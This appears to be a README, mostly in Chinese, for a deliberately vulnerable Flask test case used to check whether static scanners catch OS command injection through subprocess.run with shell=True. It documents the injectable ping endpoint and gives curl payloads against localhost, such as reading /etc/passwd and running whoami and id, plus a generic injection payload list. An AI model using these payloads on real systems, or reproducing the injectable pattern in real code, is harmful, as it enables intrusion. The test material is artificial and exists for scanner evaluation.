# Command Injection Test Case 01 - Basic (No Defense)

## 漏洞描述
本测试用例展示了操作系统命令注入漏洞，应用程序使用`shell=True`执行包含用户输入的系统命令，没有任何验证和转义。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/admin.py` - 处理管理员操作
- **服务层**: `services/system_command.py` - 执行系统命令 **(SINK点)**
- **模型层**: `models/command_log.py` - 命令日志
- **工具类**: `utils/input_formatter.py` - 输入格式化

## 数据流
```
HTTP Request (hostname parameter)
    ↓
app.py:ping_host() [SOURCE]
    ↓
AdminController.execute_ping() [PROPAGATION]
    ↓
InputFormatter.format_number() [NO SECURITY]
    ↓
SystemCommandService.ping_host() [SINK - COMMAND INJECTION]
    ↓
subprocess.run(shell=True) [OS COMMAND EXECUTION]
```

## 漏洞点

### Ping命令注入 (`services/system_command.py:13-43`)

**端点**: `/api/admin/system/ping`

**漏洞代码**:
```python
# Windows
command = f"ping -n {count} {hostname}"
# Linux/Unix
command = f"ping -c {count} {hostname}"

subprocess.run(command, shell=True, capture_output=True, text=True, timeout=10)
```

**问题**:
- 直接将用户输入的`hostname`参数拼接到shell命令中
- 使用`shell=True`启用shell命令解析
- 没有对`hostname`参数进行任何验证或转义
- 攻击者可以注入任意shell命令

**攻击示例**:
```bash
# 命令链接 - 使用分号
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "127.0.0.1; cat /etc/passwd", "count": 1}'

# 命令链接 - 使用&&
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "127.0.0.1 && whoami", "count": 1}'

# 命令替换 - 使用$()
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "127.0.0.1 && echo $(id)", "count": 1}'

# 命令替换 - 使用反引号
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d "{\"hostname\": \"127.0.0.1 && echo \`whoami\`\", \"count\": 1}"

# 管道命令
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "127.0.0.1 | ls -la", "count": 1}'
```

## 常见命令注入Payload

### Unix/Linux:
```bash
# 命令链接
; whoami
&& whoami
| whoami
|| whoami

# 命令替换
$(whoami)
`whoami`

# 反引号
`id`

# 换行符（如果未过滤）
%0a whoami
```

### Windows:
```cmd
# 命令链接
& whoami
&& whoami
| whoami

# 命令替换
$(whoami)
```

## 测试方法
```bash
# 测试1: 验证正常功能
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "localhost", "count": 2}'

# 测试2: 基础命令注入（分号）
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "localhost; id", "count": 1}'

# 测试3: 命令链接（&&）
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "localhost && echo INJECTED", "count": 1}'

# 测试4: 命令替换$()
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "localhost && echo $(whoami)", "count": 1}'

# 测试5: 反引号命令替换
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d "{\"hostname\": \"localhost && echo \`id\`\", \"count\": 1}"

# 测试6: 管道命令
curl -X POST http://localhost:5004/api/admin/system/ping \
  -H "Content-Type: application/json" \
  -d '{"hostname": "localhost | ls -la", "count": 1}'
```

## 预期检测
静态扫描工具应该检测到:
- 使用`subprocess.run()`并设置`shell=True`
- 用户输入通过字符串格式化/拼接构造命令
- 没有使用参数化或命令数组方式
- 缺少输入验证和转义
- 使用危险函数如`os.system()`, `os.popen()`等
